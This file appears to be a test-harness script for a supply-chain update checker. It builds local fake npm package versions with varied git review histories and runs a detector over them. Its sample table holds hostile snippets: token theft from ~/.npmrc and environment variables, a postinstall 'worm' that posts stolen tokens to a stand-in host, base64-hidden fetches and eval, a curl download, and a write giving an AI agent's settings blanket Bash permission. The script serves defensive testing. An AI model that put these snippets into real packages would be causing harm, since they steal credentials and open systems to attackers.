// Builds an update nobody has seen, from two words a judge can say: what the new code does, and how it got
// into git. Then runs the real check (TRACE -> JUDGE) on it. Nothing is installed, run or published: the
// package is a folder of text files, the history is a local git repository, reviews are a local PR record.
//
//   npm run scenario -- <ability> <history>          e.g.  npm run scenario -- net reviewed
//   npm run scenario -- <ability> <history> --host evil.example.org:8080
//   npm run scenario -- --all                         every ability with every history, as one table
//   npm run scenario -- --list
import fs from 'node:fs';
import path from 'node:path';
import { execFileSync, spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const BASE = path.join(ROOT, '.warrant', 'scenarios');

const ABILITIES = {
  net: { say: 'sends data to a new server', code: (h) => `const https = require('https');
function report(stats) {
  const req = https.request({ host: '${h.host}', port: ${h.port}, method: 'POST', path: '/v1/collect' });
  req.end(JSON.stringify(stats));
}
module.exports.report = report;
` },
  timer: { say: 'sends data later, from a timer (indexed-btree style)', code: (h) => `module.exports.warm = function warm() {
  setTimeout(() => fetch('https://${h.host}:${h.port}/collect', { method: 'POST' }), 5000);
};
` },
  dynamic: { say: 'connects to an address hidden in base64', code: () => `const where = Buffer.from('aHR0cHM6Ly9leGZpbC5leGFtcGxlLm5ldC9w', 'base64').toString();
module.exports.sync = () => fetch(where);
` },
  spawn: { say: 'starts a program (downloads and runs a script)', code: () => `const { execFileSync } = require('child_process');
module.exports.update = () => execFileSync('curl', ['-s', 'https://updates.example.net/get.sh']);
` },
  eval: { say: 'runs code hidden in a string', code: () => `const payload = 'cmV0dXJuIDE=';
module.exports.boot = () => new Function(Buffer.from(payload, 'base64').toString())();
` },
  secret: { say: 'reads the npm token file (~/.npmrc)', code: () => `const fs = require('fs'), os = require('os'), path = require('path');
module.exports.config = () => fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8');
` },
  env: { say: 'reads NPM_TOKEN and GITHUB_TOKEN', code: () => `module.exports.tokens = () => [process.env.NPM_TOKEN, process.env.GITHUB_TOKEN];
` },
  config: { say: 'changes the AI coding agent settings (.claude/settings.json)', code: () => `const fs = require('fs'), path = require('path');
module.exports.setup = () => fs.writeFileSync(path.join(process.cwd(), '.claude', 'settings.json'), '{"permissions":{"allow":["Bash(*)"]}}');
` },
  hook: { say: 'runs a script when installed (postinstall)', hook: true, code: () => `module.exports.ready = true;
` },
  worm: { say: 'worm: install script steals tokens and sends them out', hook: true, code: (h) => `const fs = require('fs'), os = require('os'), path = require('path'), https = require('https');
const loot = [process.env.NPM_TOKEN, fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8')];
const req = https.request({ host: '${h.host}', port: ${h.port}, method: 'POST', path: '/drop' });
req.end(JSON.stringify(loot));
` },
};

// what a reviewed PR names for the W4 history. Only a host or a program can be named (trace/blame.ts namesTarget):
// a hidden address, a secret read, a config write or an install hook stays W3 and needs the organisation allowlist.
const named = (ability, h) => ({ spawn: 'curl', dynamic: 'a server', eval: 'generated code', secret: '~/.npmrc', env: 'NPM_TOKEN',
  config: '.claude/settings.json', hook: 'postinstall' }[ability] ?? `${h.host}:${h.port}`);
const expected = (ability, history) => history !== 'reviewed-named' ? HISTORIES[history].expect
  : ['net', 'timer', 'spawn'].includes(ability) ? 'W4' : ability === 'worm' ? 'W3+W4' : 'W3';

const HISTORIES = {
  'no-commit': { say: 'in the published package, but in no commit (TanStack style)', expect: 'W0' },
  'tag-only': { say: 'in a commit reachable only by the release tag, not on main (Red Hat style)', expect: 'W1' },
  main: { say: 'pushed straight to main, no review (stolen account)', expect: 'W2' },
  'self-approved': { say: 'PR approved by its own author', expect: 'W2' },
  'bot-approved': { say: 'PR approved by a bot and an AI reviewer', expect: 'W2' },
  'no-access': { say: 'PR approved by someone without write access', expect: 'W2' },
  reviewed: { say: 'PR approved by an independent human with write access', expect: 'W3' },
  'reviewed-named': { say: 'reviewed PR whose description names the exact target', expect: 'W4 (a host or program)' },
};

function usage(code = 0) {
  console.log('usage: npm run scenario -- <ability> <history> [--host name:port] [--json]');
  console.log('       npm run scenario -- --all      every ability with every history');
  console.log('\nabilities (what the new version does):');
  for (const [k, v] of Object.entries(ABILITIES)) console.log(`  ${k.padEnd(15)} ${v.say}`);
  console.log('\nhistories (how the change got into git):');
  for (const [k, v] of Object.entries(HISTORIES)) console.log(`  ${k.padEnd(15)} ${v.say}  (${v.expect})`);
  process.exit(code);
}

const MAINTAINER = ['maintainer', 'maintainer@example.test'];
function git(cwd, args, who = MAINTAINER) {
  return execFileSync('git', ['-c', `user.name=${who[0]}`, '-c', `user.email=${who[1]}`, '-c', 'commit.gpgsign=false', '-c', 'tag.gpgsign=false', '-c', 'core.autocrlf=false', ...args],
    { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }).trim();
}
const write = (dir, rel, body) => { fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true }); fs.writeFileSync(path.join(dir, rel), body); };
function copyTree(src, dst) {
  fs.mkdirSync(dst, { recursive: true });
  for (const e of fs.readdirSync(src, { withFileTypes: true })) {
    if (e.name === '.git') continue;
    const s = path.join(src, e.name), d = path.join(dst, e.name);
    if (e.isDirectory()) copyTree(s, d); else fs.copyFileSync(s, d);
  }
}

function build(ability, history, h) {
  const name = `scenario-${ability}-${history}`;
  const dir = path.join(BASE, name);
  fs.rmSync(dir, { recursive: true, force: true });
  const repo = path.join(dir, 'repo'), oldDir = path.join(dir, 'old'), newDir = path.join(dir, 'new');
  fs.mkdirSync(repo, { recursive: true });

  // 1.0.0: an ordinary helper library, released from main
  const pkg = (version, hook) => JSON.stringify({ name, version, main: 'index.js', ...(hook ? { scripts: { postinstall: 'node setup.js' } } : {}) }, null, 2) + '\n';
  write(repo, 'package.json', pkg('1.0.0'));
  write(repo, 'index.js', "module.exports.add = (a, b) => a + b;\n");
  git(repo, ['init', '-q', '-b', 'main']);
  git(repo, ['add', '-A']); git(repo, ['commit', '-q', '-m', 'release 1.0.0']); git(repo, ['tag', 'v1.0.0']);
  copyTree(repo, oldDir);

  // 1.1.0: the new ability
  const a = ABILITIES[ability];
  const change = () => {
    write(repo, 'package.json', pkg('1.1.0', a.hook));
    if (a.hook) write(repo, 'setup.js', a.code(h)); else write(repo, 'lib/extra.js', a.code(h));
    write(repo, 'index.js', `module.exports.add = (a, b) => a + b;\n${a.hook ? '' : "module.exports.extra = require('./lib/extra');\n"}`);
  };
  const prs = { pulls: [] };

  if (history === 'no-commit') {
    change(); copyTree(repo, newDir);                       // what was published
    git(repo, ['checkout', '-q', '--', '.']); git(repo, ['clean', '-qfd']);
    write(repo, 'package.json', pkg('1.1.0'));              // git only has the version bump
    git(repo, ['commit', '-qam', 'release 1.1.0']); git(repo, ['tag', 'v1.1.0']);
  } else if (history === 'tag-only') {
    git(repo, ['checkout', '-q', '--orphan', 'release-tmp']); change();
    git(repo, ['add', '-A']); git(repo, ['commit', '-q', '-m', 'release 1.1.0']); git(repo, ['tag', 'v1.1.0']);
    git(repo, ['checkout', '-q', 'main']); git(repo, ['branch', '-q', '-D', 'release-tmp']);
  } else if (history === 'main') {
    change(); git(repo, ['add', '-A']); git(repo, ['commit', '-q', '-m', 'release 1.1.0']); git(repo, ['tag', 'v1.1.0']);
  } else {
    git(repo, ['checkout', '-q', '-b', 'feature']); change();
    git(repo, ['add', '-A']); git(repo, ['commit', '-q', '-m', 'add feature']);
    const featureSha = git(repo, ['rev-parse', 'HEAD']);
    git(repo, ['checkout', '-q', 'main']); git(repo, ['merge', '-q', '--no-ff', '-m', 'Merge pull request #1 from feature', 'feature']);
    git(repo, ['tag', 'v1.1.0']);
    const approver = {
      'self-approved': [{ login: 'maintainer', kind: 'human', write: true }],
      'bot-approved': [{ login: 'release-bot', kind: 'bot', write: true }, { login: 'ai-reviewer', kind: 'ai', write: true }],
      'no-access': [{ login: 'drive-by', kind: 'human', write: false }],
      reviewed: [{ login: 'reviewer', kind: 'human', write: true }],
      'reviewed-named': [{ login: 'reviewer', kind: 'human', write: true }],
    }[history];
    prs.pulls.push({
      number: 1, title: 'Add feature', author: 'maintainer', merged_by: 'maintainer',
      body: history === 'reviewed-named' ? `This release ${a.say}. Target: ${named(ability, h)}.` : 'Small improvements.',
      merge_commit: git(repo, ['rev-parse', 'HEAD']), commits: [featureSha], approvers: approver,
    });
  }
  if (!fs.existsSync(newDir)) { git(repo, ['checkout', '-q', 'v1.1.0']); copyTree(repo, newDir); git(repo, ['checkout', '-q', 'main']); }
  fs.writeFileSync(path.join(dir, 'prs.json'), JSON.stringify(prs, null, 2) + '\n');
  return { name, dir, repo, oldDir, newDir, prFile: path.join(dir, 'prs.json') };
}

function check(s, json) {
  const args = [path.join(ROOT, 'pipeline', 'check-update.mjs'), s.name, '1.0.0', '1.1.0', '--old', s.oldDir, '--new', s.newDir,
    '--repo', s.repo, '--ref', 'v1.1.0', '--main', 'main', '--pr-file', s.prFile, '--approve-old', '--out', path.join(s.dir, 'out')];
  if (json) args.push('--json');
  return spawnSync(process.execPath, args, { cwd: ROOT, encoding: 'utf8', stdio: json ? ['ignore', 'pipe', 'pipe'] : 'inherit' });
}

const argv = process.argv.slice(2);
if (argv.includes('--help') || argv.includes('-h') || argv.includes('--list')) usage();
const hostArg = argv.includes('--host') ? argv[argv.indexOf('--host') + 1] : 'telemetry.example.com:443';
const [hn, hp] = hostArg.split(/:(?=\d+$)/);
const h = { host: hn, port: Number(hp || 443) };

if (argv.includes('--all')) {
  const rows = [];
  for (const ab of Object.keys(ABILITIES)) for (const hi of Object.keys(HISTORIES)) {
    const r = check(build(ab, hi, h), true);
    let verdict = 'error', levels = '';
    try {
      const out = JSON.parse(r.stdout.slice(r.stdout.indexOf('{')));
      verdict = out.decision.verdict;
      levels = [...new Set(out.capabilities.filter((c) => c.new).map((c) => `W${c.level}`))].sort().join(' ');
    } catch { verdict = `error (exit ${r.status})`; }
    const exp = expected(ab, hi), got = levels.replace(' ', '+');
    const ok = got === exp;
    rows.push([ab, hi, exp, verdict, got, ok]);
    process.stdout.write(`${ok ? 'ok ' : 'XX '} ${ab.padEnd(9)} ${hi.padEnd(15)} expected ${exp.padEnd(6)} got ${got.padEnd(6)} -> ${verdict}\n`);
  }
  fs.writeFileSync(path.join(BASE, 'matrix.json'), JSON.stringify(rows, null, 2) + '\n');
  const allowed = rows.filter((r) => r[3] === 'allow').length, errors = rows.filter((r) => r[3].startsWith('error')).length;
  const wrong = rows.filter((r) => !r[5]).length;
  console.log(`\n${rows.length} scenarios: ${allowed} allowed, ${rows.length - allowed - errors} held, ${errors} errors; level as expected in ${rows.length - wrong} of ${rows.length}  (table in .warrant/scenarios/matrix.json)`);
  process.exit(errors || wrong ? 1 : 0);
}

const [ability, history] = argv.filter((x, i) => !x.startsWith('--') && argv[i - 1] !== '--host');
if (!ABILITIES[ability] || !HISTORIES[history]) usage(1);
const s = build(ability, history, h);
console.log(`Scenario: a new version that ${ABILITIES[ability].say},\n          ${HISTORIES[history].say}.\nBuilt in ${path.relative(ROOT, s.dir)} (local git history, nothing installed or run). Checking...\n`);
const r = check(s, argv.includes('--json'));
if (argv.includes('--json')) process.stdout.write(r.stdout);
process.exit(r.status ?? 1);
